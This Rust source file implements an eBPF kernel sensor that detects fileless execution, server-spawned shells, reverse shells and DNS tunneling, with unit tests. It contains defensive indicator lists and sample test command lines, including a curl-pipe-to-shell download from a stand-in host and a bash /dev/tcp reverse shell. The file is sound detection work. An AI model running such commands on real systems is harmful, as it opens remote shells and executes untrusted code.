//! Optional Linux eBPF kernel telemetry sensor (`aya`) for `soar-agent`.
//!
//! Captures telemetry invisible to user-space `/proc` polling:
//! - Rule `110060` (MITRE `T1620`): Fileless execution (`memfd_create`, `/proc/self/fd/*`, `memfd:*`).
//! - Rule `110061` (MITRE `T1059`): Short-lived process-chain execution (`sched_process_exec`).
//! - Rule `110062` (MITRE `T1071.004`): Egress DNS tunneling / high-entropy C2 queries (`udp_sendmsg`).
//!
//! Zero-dependency user-space mode remains the default. Enable kernel loading by compiling
//! on Linux with `--features ebpf` and passing `--ebpf` (or `SOAR_EBPF_ENABLED=1`).
//! If kernel BTF, privileges, or the compiled eBPF object are unavailable, the sensor
//! logs a warning and gracefully falls back to user-space `/proc` polling.

#[cfg(all(target_os = "linux", feature = "ebpf"))]
use crate::post_payload_with_retry;
use reqwest::Client;
use serde_json::{json, Value};
#[cfg(all(target_os = "linux", feature = "ebpf"))]
use std::collections::HashMap;
use std::net::Ipv4Addr;
use std::path::Path;
use std::sync::{
    atomic::{AtomicBool, Ordering},
    Arc,
};
#[cfg(all(target_os = "linux", feature = "ebpf"))]
use std::time::{Duration, Instant};
#[cfg(all(target_os = "linux", feature = "ebpf"))]
use tracing::info;
use tracing::warn;

pub const DEFAULT_EBPF_OBJECT_PATH: &str = "/usr/local/lib/str8/soar-ebpf-probes.o";
pub const RAW_EVENT_SIZE: usize = 440;
#[cfg(all(target_os = "linux", feature = "ebpf"))]
const DEDUP_WINDOW_SECS: u64 = 60;

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
#[repr(u8)]
pub enum EbpfEventKind {
    Exec = 1,
    MemfdCreate = 2,
    DnsEgress = 3,
}

impl EbpfEventKind {
    pub fn from_u8(v: u8) -> Option<Self> {
        match v {
            1 => Some(Self::Exec),
            2 => Some(Self::MemfdCreate),
            3 => Some(Self::DnsEgress),
            _ => None,
        }
    }

    pub fn as_str(&self) -> &'static str {
        match self {
            Self::Exec => "sched_process_exec",
            Self::MemfdCreate => "sys_enter_memfd_create",
            Self::DnsEgress => "dns_egress",
        }
    }
}

/// Fixed-size binary ABI shared between `agent-rs/ebpf-probes` (`RingBuf`) and user-space.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RawEbpfEvent {
    pub kind: EbpfEventKind,
    pub flags: u8,
    pub dst_port: u16,
    pub pid: u32,
    pub ppid: u32,
    pub uid: u32,
    pub dst_ip_v4: u32,
    pub comm: String,
    pub parent_comm: String,
    pub target: String,
    pub cmdline: String,
}

impl RawEbpfEvent {
    /// Decode a 440-byte little-endian eBPF ring-buffer event without `unsafe`.
    pub fn from_bytes(buf: &[u8]) -> Option<Self> {
        if buf.len() < RAW_EVENT_SIZE {
            return None;
        }
        let kind = EbpfEventKind::from_u8(buf[0])?;
        let flags = buf[1];
        let dst_port = u16::from_le_bytes([buf[2], buf[3]]);
        let pid = u32::from_le_bytes([buf[4], buf[5], buf[6], buf[7]]);
        let ppid = u32::from_le_bytes([buf[8], buf[9], buf[10], buf[11]]);
        let uid = u32::from_le_bytes([buf[12], buf[13], buf[14], buf[15]]);
        let dst_ip_v4 = u32::from_le_bytes([buf[16], buf[17], buf[18], buf[19]]);
        // Bytes 20..24 reserved alignment padding.
        let comm = read_c_string(&buf[24..40]);
        let parent_comm = read_c_string(&buf[40..56]);
        let target = read_c_string(&buf[56..248]);
        let cmdline = read_c_string(&buf[248..440]);
        Some(Self {
            kind,
            flags,
            dst_port,
            pid,
            ppid,
            uid,
            dst_ip_v4,
            comm,
            parent_comm,
            target,
            cmdline,
        })
    }

    #[cfg(test)]
    pub fn to_bytes(&self) -> [u8; RAW_EVENT_SIZE] {
        let mut out = [0u8; RAW_EVENT_SIZE];
        out[0] = self.kind as u8;
        out[1] = self.flags;
        out[2..4].copy_from_slice(&self.dst_port.to_le_bytes());
        out[4..8].copy_from_slice(&self.pid.to_le_bytes());
        out[8..12].copy_from_slice(&self.ppid.to_le_bytes());
        out[12..16].copy_from_slice(&self.uid.to_le_bytes());
        out[16..20].copy_from_slice(&self.dst_ip_v4.to_le_bytes());
        write_c_string(&mut out[24..40], &self.comm);
        write_c_string(&mut out[40..56], &self.parent_comm);
        write_c_string(&mut out[56..248], &self.target);
        write_c_string(&mut out[248..440], &self.cmdline);
        out
    }

    pub fn dst_ip_string(&self) -> String {
        if self.dst_ip_v4 == 0 {
            String::new()
        } else {
            Ipv4Addr::from(self.dst_ip_v4.to_be()).to_string()
        }
    }
}

fn read_c_string(slice: &[u8]) -> String {
    let end = slice.iter().position(|&b| b == 0).unwrap_or(slice.len());
    String::from_utf8_lossy(&slice[..end]).trim().to_string()
}

#[cfg(test)]
fn write_c_string(dst: &mut [u8], s: &str) {
    let bytes = s.as_bytes();
    let len = bytes.len().min(dst.len().saturating_sub(1));
    dst[..len].copy_from_slice(&bytes[..len]);
}

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct EbpfRuleHit {
    pub rule_id: &'static str,
    pub level: u8,
    pub description: &'static str,
    pub mitre_id: &'static str,
    pub mitre_tactic: &'static str,
    pub reason: String,
}

const BENIGN_MEMFD_CALLERS: &[&str] = &[
    "chromium",
    "chrome",
    "firefox",
    "Web Content",
    "pipewire",
    "pulseaudio",
    "wireplumber",
    "wayland",
    "sway",
    "hyprland",
    "gnome-shell",
    "kwin",
    "Xorg",
    "Xwayland",
    "electron",
    "code",
    "mesa",
    "gst-plugin",
];

const SERVER_PARENTS: &[&str] = &[
    "nginx",
    "apache2",
    "httpd",
    "php-fpm",
    "php",
    "java",
    "node",
    "ruby",
    "gunicorn",
    "uvicorn",
    "soffice.bin",
    "postgres",
    "mysqld",
    "redis-server",
];

const SUSPICIOUS_CHILDREN: &[&str] = &[
    "sh", "bash", "dash", "zsh", "ash", "curl", "wget", "nc", "ncat", "netcat", "socat", "perl",
    "python", "python3", "php",
];

const BENIGN_DNS_SUFFIXES: &[&str] = &[
    ".in-addr.arpa",
    ".ip6.arpa",
    ".local",
    ".internal",
    ".home.arpa",
    ".googleapis.com",
    ".cloudfront.net",
    ".amazonaws.com",
    ".akamaiedge.net",
    ".fastly.net",
    ".github.com",
];

const HIGH_RISK_TLDS: &[&str] = &[".onion", ".bit", ".bazar", ".coin", ".emc"];

pub fn shannon_entropy_ascii(s: &str) -> f64 {
    if s.is_empty() {
        return 0.0;
    }
    let mut counts = [0u32; 256];
    let bytes = s.as_bytes();
    for &b in bytes {
        counts[b as usize] += 1;
    }
    let len = bytes.len() as f64;
    let mut entropy = 0.0;
    for &c in &counts {
        if c > 0 {
            let p = c as f64 / len;
            entropy -= p * p.log2();
        }
    }
    entropy
}

fn is_fileless_exec_path(path: &str) -> bool {
    let lower = path.to_ascii_lowercase();
    lower.starts_with("/proc/self/fd/")
        || (lower.starts_with("/proc/") && lower.contains("/fd/"))
        || lower.starts_with("memfd:")
        || lower.starts_with("/dev/shm/")
}

fn has_reverse_shell_or_cradle(cmdline: &str) -> Option<&'static str> {
    let lower = cmdline.to_ascii_lowercase();
    let indicators: &[(&str, &str)] = &[
        ("/dev/tcp/", "bash /dev/tcp reverse shell"),
        ("/dev/udp/", "bash /dev/udp reverse shell"),
        ("mkfifo ", "named-pipe reverse shell (mkfifo)"),
        ("base64 -d", "encoded payload decode in shell pipeline"),
        ("base64 --decode", "encoded payload decode in shell pipeline"),
        ("| sh", "piped shell execution cradle"),
        ("| bash", "piped bash execution cradle"),
        ("|sh", "piped shell execution cradle"),
        ("|bash", "piped bash execution cradle"),
        ("chmod +x /tmp/", "staged temporary binary execution"),
        ("chmod 777 /tmp/", "staged temporary binary execution"),
        ("python3 -c", "inline python execution"),
        ("perl -e", "inline perl execution"),
    ];
    for (needle, reason) in indicators {
        if lower.contains(needle) {
            return Some(*reason);
        }
    }
    None
}

/// Evaluate a decoded kernel eBPF event against str8 behavioral telemetry rules (`110060..110062`).
pub fn evaluate_ebpf_event(ev: &RawEbpfEvent) -> Option<EbpfRuleHit> {
    match ev.kind {
        EbpfEventKind::MemfdCreate => {
            let caller = ev.comm.as_str();
            if BENIGN_MEMFD_CALLERS
                .iter()
                .any(|b| caller.eq_ignore_ascii_case(b) || caller.to_ascii_lowercase().starts_with(&b.to_ascii_lowercase()))
            {
                return None;
            }
            Some(EbpfRuleHit {
                rule_id: "110060",
                level: 11,
                description: "Linux eBPF: Suspicious anonymous memfd_create (potential fileless execution)",
                mitre_id: "T1620",
                mitre_tactic: "Defense Evasion",
                reason: format!(
                    "process '{}' (pid={}) invoked memfd_create(name='{}')",
                    ev.comm, ev.pid, ev.target
                ),
            })
        }
        EbpfEventKind::Exec => {
            if is_fileless_exec_path(&ev.target) {
                return Some(EbpfRuleHit {
                    rule_id: "110060",
                    level: 12,
                    description: "Linux eBPF: Fileless binary execution from memfd or /dev/shm",
                    mitre_id: "T1620",
                    mitre_tactic: "Defense Evasion",
                    reason: format!(
                        "process '{}' (pid={}, ppid={}) executed '{}'",
                        ev.comm, ev.pid, ev.ppid, ev.target
                    ),
                });
            }

            let parent_lower = ev.parent_comm.to_ascii_lowercase();
            let child_lower = ev.comm.to_ascii_lowercase();
            let server_spawned_shell = SERVER_PARENTS.iter().any(|p| parent_lower == *p)
                && SUSPICIOUS_CHILDREN.iter().any(|c| child_lower == *c);
            if server_spawned_shell {
                return Some(EbpfRuleHit {
                    rule_id: "110061",
                    level: 10,
                    description: "Linux eBPF: Server/service process spawned interactive shell or downloader",
                    mitre_id: "T1059",
                    mitre_tactic: "Execution",
                    reason: format!(
                        "parent '{}' (ppid={}) spawned '{}' (pid={}): {}",
                        ev.parent_comm, ev.ppid, ev.comm, ev.pid, ev.cmdline
                    ),
                });
            }

            if let Some(cradle_reason) = has_reverse_shell_or_cradle(&ev.cmdline) {
                return Some(EbpfRuleHit {
                    rule_id: "110061",
                    level: 10,
                    description: "Linux eBPF: Short-lived shell cradle or reverse-shell execution",
                    mitre_id: "T1059.004",
                    mitre_tactic: "Execution",
                    reason: format!(
                        "{cradle_reason} via '{}' (pid={}, ppid={})",
                        ev.comm, ev.pid, ev.ppid
                    ),
                });
            }
            None
        }
        EbpfEventKind::DnsEgress => {
            let domain = ev.target.trim().trim_end_matches('.').to_ascii_lowercase();
            if domain.is_empty() || !domain.contains('.') {
                return None;
            }
            if BENIGN_DNS_SUFFIXES.iter().any(|sfx| domain.ends_with(sfx)) {
                return None;
            }
            if HIGH_RISK_TLDS.iter().any(|tld| domain.ends_with(tld)) {
                return Some(EbpfRuleHit {
                    rule_id: "110062",
                    level: 9,
                    description: "Linux eBPF: Egress DNS query to high-risk anonymous/C2 TLD",
                    mitre_id: "T1071.004",
                    mitre_tactic: "Command and Control",
                    reason: format!(
                        "process '{}' (pid={}) queried high-risk domain '{}'",
                        ev.comm, ev.pid, domain
                    ),
                });
            }
            let first_label = domain.split('.').next().unwrap_or("");
            let entropy = shannon_entropy_ascii(first_label);
            let is_tunnel = (first_label.len() >= 24 && entropy >= 3.8)
                || (domain.len() >= 64 && first_label.len() >= 18 && entropy >= 3.5);
            if is_tunnel {
                return Some(EbpfRuleHit {
                    rule_id: "110062",
                    level: 8,
                    description: "Linux eBPF: High-entropy egress DNS query (suspected DNS tunneling/C2)",
                    mitre_id: "T1071.004",
                    mitre_tactic: "Command and Control",
                    reason: format!(
                        "process '{}' (pid={}) queried '{}' (label_len={}, entropy={:.2})",
                        ev.comm,
                        ev.pid,
                        domain,
                        first_label.len(),
                        entropy
                    ),
                });
            }
            None
        }
    }
}

/// Build a normalized str8 alert JSON payload from a kernel eBPF rule match.
pub fn build_ebpf_alert_payload(
    agent_id: &str,
    agent_name: &str,
    ev: &RawEbpfEvent,
    hit: &EbpfRuleHit,
) -> Value {
    let ts = chrono::Utc::now().to_rfc3339();
    json!({
        "timestamp": ts,
        "agent": {
            "id": agent_id,
            "name": agent_name,
        },
        "rule": {
            "id": hit.rule_id,
            "level": hit.level,
            "description": hit.description,
            "groups": ["soar_agent", "ebpf", "linux_kernel"],
            "mitre": {
                "id": [hit.mitre_id],
                "tactic": [hit.mitre_tactic],
            },
        },
        "data": {
            "sensor": "ebpf-aya",
            "reason": hit.reason,
            "ebpf": {
                "kind": ev.kind.as_str(),
                "pid": ev.pid,
                "ppid": ev.ppid,
                "uid": ev.uid,
                "comm": ev.comm,
                "parent_comm": ev.parent_comm,
                "target": ev.target,
                "cmdline": ev.cmdline,
                "dst_ip": ev.dst_ip_string(),
                "dst_port": ev.dst_port,
            }
        }
    })
}

/// Check host kernel readiness for CO-RE eBPF loading.
pub fn check_kernel_ebpf_support(object_path: &str) -> Result<(), String> {
    if !cfg!(target_os = "linux") {
        return Err("eBPF sensor is only supported on Linux hosts".to_string());
    }
    if !Path::new("/sys/kernel/btf/vmlinux").exists() {
        return Err("kernel BTF (/sys/kernel/btf/vmlinux) is not available".to_string());
    }
    if !Path::new(object_path).exists() {
        return Err(format!(
            "compiled eBPF probe object not found at '{object_path}'"
        ));
    }
    Ok(())
}

/// Spawn the optional Linux eBPF sensor. Sets `ebpf_active` to `true` only when
/// probes are genuinely attached; otherwise logs and leaves user-space `/proc` fallback active.
#[allow(clippy::too_many_arguments)]
pub fn spawn_ebpf_sensor(
    enabled: bool,
    object_path: String,
    http: Client,
    webhook: String,
    webhook_secret: String,
    fleet_poll_token: String,
    agent_id: String,
    agent_name: String,
    ebpf_active: Arc<AtomicBool>,
) {
    if !enabled {
        ebpf_active.store(false, Ordering::Relaxed);
        return;
    }

    if let Err(reason) = check_kernel_ebpf_support(&object_path) {
        warn!(
            reason = %reason,
            "eBPF sensor unavailable; continuing in zero-dependency user-space mode"
        );
        ebpf_active.store(false, Ordering::Relaxed);
        return;
    }

    #[cfg(all(target_os = "linux", feature = "ebpf"))]
    {
        tokio::spawn(async move {
            if let Err(err) = run_aya_loop(
                &object_path,
                http,
                webhook,
                webhook_secret,
                fleet_poll_token,
                agent_id,
                agent_name,
                ebpf_active.clone(),
            )
            .await
            {
                ebpf_active.store(false, Ordering::Relaxed);
                warn!(
                    error = %err,
                    "eBPF Aya sensor failed to attach; user-space /proc fallback remains active"
                );
            }
        });
    }

    #[cfg(not(all(target_os = "linux", feature = "ebpf")))]
    {
        let _ = (http, webhook, webhook_secret, fleet_poll_token, agent_id, agent_name);
        warn!(
            object = %object_path,
            "eBPF requested (--ebpf), but binary was built without `--features ebpf`; continuing in user-space mode"
        );
        ebpf_active.store(false, Ordering::Relaxed);
    }
}

#[cfg(all(target_os = "linux", feature = "ebpf"))]
#[allow(clippy::too_many_arguments)]
async fn run_aya_loop(
    object_path: &str,
    http: Client,
    webhook: String,
    webhook_secret: String,
    fleet_poll_token: String,
    agent_id: String,
    agent_name: String,
    ebpf_active: Arc<AtomicBool>,
) -> anyhow::Result<()> {
    use aya::{
        maps::RingBuf,
        programs::{KProbe, TracePoint},
        Ebpf,
    };

    let mut bpf = Ebpf::load_file(object_path)?;

    if let Some(prog) = bpf.program_mut("handle_sched_process_exec") {
        let tp: &mut TracePoint = prog.try_into()?;
        tp.load()?;
        tp.attach("sched", "sched_process_exec")?;
    }
    if let Some(prog) = bpf.program_mut("handle_sys_enter_memfd_create") {
        let tp: &mut TracePoint = prog.try_into()?;
        tp.load()?;
        tp.attach("syscalls", "sys_enter_memfd_create")?;
    }
    if let Some(prog) = bpf.program_mut("handle_udp_sendmsg") {
        let kp: &mut KProbe = prog.try_into()?;
        kp.load()?;
        kp.attach("udp_sendmsg", 0)?;
    }

    let mut ring = RingBuf::try_from(
        bpf.take_map("EVENTS")
            .ok_or_else(|| anyhow::anyhow!("eBPF map 'EVENTS' missing in {object_path}"))?,
    )?;

    ebpf_active.store(true, Ordering::Relaxed);
    info!(object = %object_path, "Linux eBPF sensor (aya) attached and streaming kernel telemetry");

    let mut dedup: HashMap<String, Instant> = HashMap::new();
    loop {
        while let Some(item) = ring.next() {
            let Some(ev) = RawEbpfEvent::from_bytes(&item) else {
                continue;
            };
            let Some(hit) = evaluate_ebpf_event(&ev) else {
                continue;
            };
            let key = format!("{}:{}:{}:{}", hit.rule_id, ev.comm, ev.target, ev.pid);
            let now = Instant::now();
            if dedup
                .get(&key)
                .map(|t| now.duration_since(*t) < Duration::from_secs(DEDUP_WINDOW_SECS))
                .unwrap_or(false)
            {
                continue;
            }
            dedup.insert(key, now);
            dedup.retain(|_, t| now.duration_since(*t) < Duration::from_secs(DEDUP_WINDOW_SECS * 2));

            let payload = build_ebpf_alert_payload(&agent_id, &agent_name, &ev, &hit);
            let _ = post_payload_with_retry(
                &http,
                &webhook,
                &webhook_secret,
                &fleet_poll_token,
                &payload,
                &ev.target,
            )
            .await;
        }
        tokio::time::sleep(Duration::from_millis(50)).await;
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn raw_event_binary_roundtrip_decodes_cleanly() {
        let ev = RawEbpfEvent {
            kind: EbpfEventKind::Exec,
            flags: 1,
            dst_port: 53,
            pid: 4242,
            ppid: 1024,
            uid: 1000,
            dst_ip_v4: u32::from(Ipv4Addr::new(8, 8, 8, 8)).to_be(),
            comm: "bash".into(),
            parent_comm: "nginx".into(),
            target: "/bin/bash".into(),
            cmdline: "bash -c 'curl http://evil.test/s.sh | sh'".into(),
        };
        let bytes = ev.to_bytes();
        assert_eq!(bytes.len(), RAW_EVENT_SIZE);
        let decoded = RawEbpfEvent::from_bytes(&bytes).expect("valid decode");
        assert_eq!(decoded, ev);
        assert_eq!(decoded.dst_ip_string(), "8.8.8.8");
    }

    #[test]
    fn detects_fileless_memfd_and_skips_benign_browser() {
        let benign = RawEbpfEvent {
            kind: EbpfEventKind::MemfdCreate,
            flags: 0,
            dst_port: 0,
            pid: 101,
            ppid: 1,
            uid: 1000,
            dst_ip_v4: 0,
            comm: "chromium".into(),
            parent_comm: "systemd".into(),
            target: "mojo-shm".into(),
            cmdline: String::new(),
        };
        assert!(evaluate_ebpf_event(&benign).is_none());

        let malicious = RawEbpfEvent {
            comm: "dropper".into(),
            target: "payload".into(),
            ..benign
        };
        let hit = evaluate_ebpf_event(&malicious).expect("should detect fileless memfd");
        assert_eq!(hit.rule_id, "110060");
        assert_eq!(hit.mitre_id, "T1620");

        let fd_exec = RawEbpfEvent {
            kind: EbpfEventKind::Exec,
            flags: 0,
            dst_port: 0,
            pid: 202,
            ppid: 101,
            uid: 0,
            dst_ip_v4: 0,
            comm: "kworker".into(),
            parent_comm: "python3".into(),
            target: "/proc/self/fd/3".into(),
            cmdline: "/proc/self/fd/3 --daemon".into(),
        };
        let hit2 = evaluate_ebpf_event(&fd_exec).expect("should detect /proc/self/fd exec");
        assert_eq!(hit2.rule_id, "110060");
        assert_eq!(hit2.level, 12);
    }

    #[test]
    fn detects_short_lived_server_shell_and_cradle() {
        let ev = RawEbpfEvent {
            kind: EbpfEventKind::Exec,
            flags: 0,
            dst_port: 0,
            pid: 3333,
            ppid: 999,
            uid: 33,
            dst_ip_v4: 0,
            comm: "sh".into(),
            parent_comm: "nginx".into(),
            target: "/bin/sh".into(),
            cmdline: "sh -c id".into(),
        };
        let hit = evaluate_ebpf_event(&ev).expect("nginx spawning sh must alert");
        assert_eq!(hit.rule_id, "110061");
        assert_eq!(hit.mitre_id, "T1059");

        let rev_shell = RawEbpfEvent {
            parent_comm: "bash".into(),
            comm: "bash".into(),
            cmdline: "bash -i >& /dev/tcp/198.51.100.2/4444 0>&1".into(),
            ..ev
        };
        let hit2 = evaluate_ebpf_event(&rev_shell).expect("reverse shell must alert");
        assert_eq!(hit2.rule_id, "110061");
        assert_eq!(hit2.mitre_id, "T1059.004");
    }

    #[test]
    fn detects_dns_tunneling_and_ignores_benign_cdn() {
        let tunnel = RawEbpfEvent {
            kind: EbpfEventKind::DnsEgress,
            flags: 0,
            dst_port: 53,
            pid: 777,
            ppid: 1,
            uid: 1000,
            dst_ip_v4: u32::from(Ipv4Addr::new(1, 1, 1, 1)).to_be(),
            comm: "exfil-bin".into(),
            parent_comm: "systemd".into(),
            target: "a9f4k2m8q7z1x6c3v5b0n9p2r4t8w1y6.c2.attacker.example".into(),
            cmdline: String::new(),
        };
        let hit = evaluate_ebpf_event(&tunnel).expect("high-entropy DNS tunnel must alert");
        assert_eq!(hit.rule_id, "110062");
        assert_eq!(hit.mitre_id, "T1071.004");

        let benign_cdn = RawEbpfEvent {
            target: "a9f4k2m8q7z1x6c3v5b0n9p2r4t8w1y6.cloudfront.net".into(),
            ..tunnel.clone()
        };
        assert!(evaluate_ebpf_event(&benign_cdn).is_none());

        let payload = build_ebpf_alert_payload("agent-01", "linux-host", &tunnel, &hit);
        assert_eq!(payload["rule"]["id"], "110062");
        assert_eq!(payload["data"]["sensor"], "ebpf-aya");
        assert_eq!(payload["data"]["ebpf"]["dst_ip"], "1.1.1.1");
    }

    #[test]
    fn missing_object_reports_clean_fallback_reason() {
        let res = check_kernel_ebpf_support("/nonexistent/path/to/soar-ebpf-probes.o");
        assert!(res.is_err());
    }
}
